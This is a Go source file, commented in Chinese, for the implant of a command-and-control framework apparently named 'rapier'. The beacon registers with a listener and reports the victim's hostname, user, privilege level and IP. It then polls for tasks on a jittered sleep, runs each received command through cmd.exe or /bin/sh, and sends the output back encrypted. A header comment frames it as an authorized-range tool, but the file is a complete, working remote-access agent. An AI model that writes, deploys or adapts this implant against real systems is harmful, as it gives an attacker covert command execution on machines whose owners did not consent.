// Implant — 由 C2 listener 生成的 beacon 二进制。
//
// 构建时通过 -ldflags -X 注入：
//   main.endpoint   listener URL（如 http://127.0.0.1:8443）
//   main.keyHex     32 字节 master key 的 hex（与 listener 相同）
//   main.pairCode   checkin 配对码
//   main.listenerID listener 数字 id
//
// 运行流程：
//   1. checkin → 拿到 beacon_id + token；
//   2. 循环：按 sleep+jitter 休眠 → beat（心跳 + 拉任务）→ 逐个执行命令 → result 回传；
//   3. 收到 killed/连续失败时退出。
//
// 只依赖标准库 + internal/c2，交叉编译到 windows/linux/darwin × amd64/arm64。
// 这是授权隔离靶场内的 C2 组件，由操作者自行负责使用边界。
package main

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"runtime"
	"strings"
	"time"

	"github.com/RainClv/rapier/internal/c2"
)

// 以下变量由构建时 -ldflags -X 注入。
var (
	endpoint   = ""
	keyHex     = ""
	pairCode   = ""
	listenerID = "0"
)

type session struct {
	beaconID string
	token    string
	seq      int64
	key      []byte
	client   *http.Client
	profile  c2.Profile
}

func main() {
	if endpoint == "" || keyHex == "" {
		fmt.Fprintln(os.Stderr, "implant not configured: endpoint/key missing (build with -ldflags -X)")
		os.Exit(1)
	}
	master, err := hex.DecodeString(keyHex)
	if err != nil || len(master) != 32 {
		fmt.Fprintln(os.Stderr, "bad key")
		os.Exit(1)
	}
	key, _ := c2.DeriveKey(master, "c2-channel")
	s := &session{
		key: key,
		client: &http.Client{Timeout: 30 * time.Second},
		profile: c2.Profile{SleepMs: 5000, JitterMinMs: 1000, JitterMaxMs: 3000},
	}
	if err := s.checkin(); err != nil {
		fmt.Fprintln(os.Stderr, "checkin failed:", err)
		os.Exit(1)
	}
	s.loop()
}

func (s *session) post(path string, e c2.Envelope) (c2.Envelope, error) {
	blob, err := c2.Seal(s.key, e)
	if err != nil {
		return c2.Envelope{}, err
	}
	url := strings.TrimRight(endpoint, "/") + path
	if path == "/c2/checkin" {
		url += "?listener=" + listenerID
	}
	req, err := http.NewRequestWithContext(context.Background(), http.MethodPost, url, bytes.NewReader(blob))
	if err != nil {
		return c2.Envelope{}, err
	}
	req.Header.Set("Content-Type", "application/octet-stream")
	resp, err := s.client.Do(req)
	if err != nil {
		return c2.Envelope{}, err
	}
	defer resp.Body.Close()
	if resp.StatusCode != 200 {
		b, _ := io.ReadAll(io.LimitReader(resp.Body, 512))
		return c2.Envelope{}, fmt.Errorf("http %d: %s", resp.StatusCode, strings.TrimSpace(string(b)))
	}
	body, err := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	if err != nil {
		return c2.Envelope{}, err
	}
	return c2.Open(s.key, body)
}

func (s *session) checkin() error {
	cp, _ := json.Marshal(c2.CheckinPayload{
		Hostname: hostName(), Username: userName(), Privilege: privilege(),
		OS: runtime.GOOS, Arch: runtime.GOARCH, PID: os.Getpid(), ExternalIP: externalIP(),
	})
	s.seq = 1
	e := c2.Envelope{V: 1, Type: c2.MsgCheckin, Token: pairCode, Seq: s.seq, Timestamp: c2.NowUnix(), Payload: cp}
	ack, err := s.post("/c2/checkin", e)
	if err != nil {
		return err
	}
	var reg struct {
		BeaconID  string `json:"beacon_id"`
		Token     string `json:"token"`
		SleepMs   int    `json:"sleep_ms"`
		JitterMin int    `json:"jitter_min_ms"`
		JitterMax int    `json:"jitter_max_ms"`
	}
	if err := json.Unmarshal(ack.Payload, &reg); err != nil || reg.BeaconID == "" || reg.Token == "" {
		return fmt.Errorf("bad checkin ack")
	}
	s.beaconID, s.token = reg.BeaconID, reg.Token
	s.seq++
	s.profile = c2.Profile{SleepMs: reg.SleepMs, JitterMinMs: reg.JitterMin, JitterMaxMs: reg.JitterMax}
	return nil
}

func (s *session) loop() {
	fails := 0
	for {
		time.Sleep(time.Duration(s.profile.NextSleep()) * time.Millisecond)
		s.seq++
		e := c2.Envelope{V: 1, Type: c2.MsgHeartbeat, BeaconID: s.beaconID, Token: s.token, Seq: s.seq, Timestamp: c2.NowUnix()}
		resp, err := s.post("/c2/beat", e)
		if err != nil {
			fails++
			if fails >= 10 {
				return
			}
			continue
		}
		fails = 0
		var data struct {
			Tasks     []c2.TaskPayload `json:"tasks"`
			SleepMs   int              `json:"sleep_ms"`
			JitterMin int              `json:"jitter_min_ms"`
			JitterMax int              `json:"jitter_max_ms"`
		}
		if err := json.Unmarshal(resp.Payload, &data); err != nil {
			continue
		}
		if data.SleepMs > 0 {
			s.profile = c2.Profile{SleepMs: data.SleepMs, JitterMinMs: data.JitterMin, JitterMaxMs: data.JitterMax}
		}
		for _, task := range data.Tasks {
			s.runTask(task)
		}
	}
}

func (s *session) runTask(task c2.TaskPayload) {
	start := time.Now()
	out, code := execCommand(task)
	s.seq++
	sum := sha256.Sum256([]byte(out))
	rp, _ := json.Marshal(c2.ResultPayload{
		TaskID: task.TaskID, ExitCode: code, Output: out,
		OutputSha256: hex.EncodeToString(sum[:]), DurationMs: time.Since(start).Milliseconds(),
	})
	e := c2.Envelope{V: 1, Type: c2.MsgResult, BeaconID: s.beaconID, Token: s.token, Seq: s.seq, Timestamp: c2.NowUnix(), Payload: rp}
	_, _ = s.post("/c2/result", e) // 失败由下次心跳重试窗口自然覆盖；任务状态由服务端控制
}

func execCommand(task c2.TaskPayload) (string, int) {
	shell := task.Shell
	if shell == "" {
		if runtime.GOOS == "windows" {
			shell = "cmd.exe"
		} else {
			shell = "/bin/sh"
		}
	}
	ctx := context.Background()
	if task.Timeout > 0 {
		var cancel context.CancelFunc
		ctx, cancel = context.WithTimeout(ctx, time.Duration(task.Timeout)*time.Second)
		defer cancel()
	}
	args := []string{"-c", task.Cmd}
	if runtime.GOOS == "windows" {
		args = []string{"/c", task.Cmd}
	}
	cmd := exec.CommandContext(ctx, shell, args...)
	var buf bytes.Buffer
	cmd.Stdout = &buf
	cmd.Stderr = &buf
	err := cmd.Run()
	if err != nil {
		if ctx.Err() != nil {
			return buf.String() + "\n[timeout]", -1
		}
		return buf.String() + "\n[error] " + err.Error(), 1
	}
	return buf.String(), 0
}

func hostName() string { h, _ := os.Hostname(); return h }
func userName() string {
	if u := os.Getenv("USER"); u != "" {
		return u
	}
	return os.Getenv("USERNAME") // windows
}
func privilege() string {
	if runtime.GOOS != "windows" && os.Geteuid() == 0 {
		return "root"
	}
	return "user"
}
func externalIP() string {
	conn, err := net.DialTimeout("udp", "8.8.8.8:53", 500*time.Millisecond)
	if err != nil {
		return ""
	}
	defer conn.Close()
	host, _, _ := net.SplitHostPort(conn.LocalAddr().String())
	return host
}
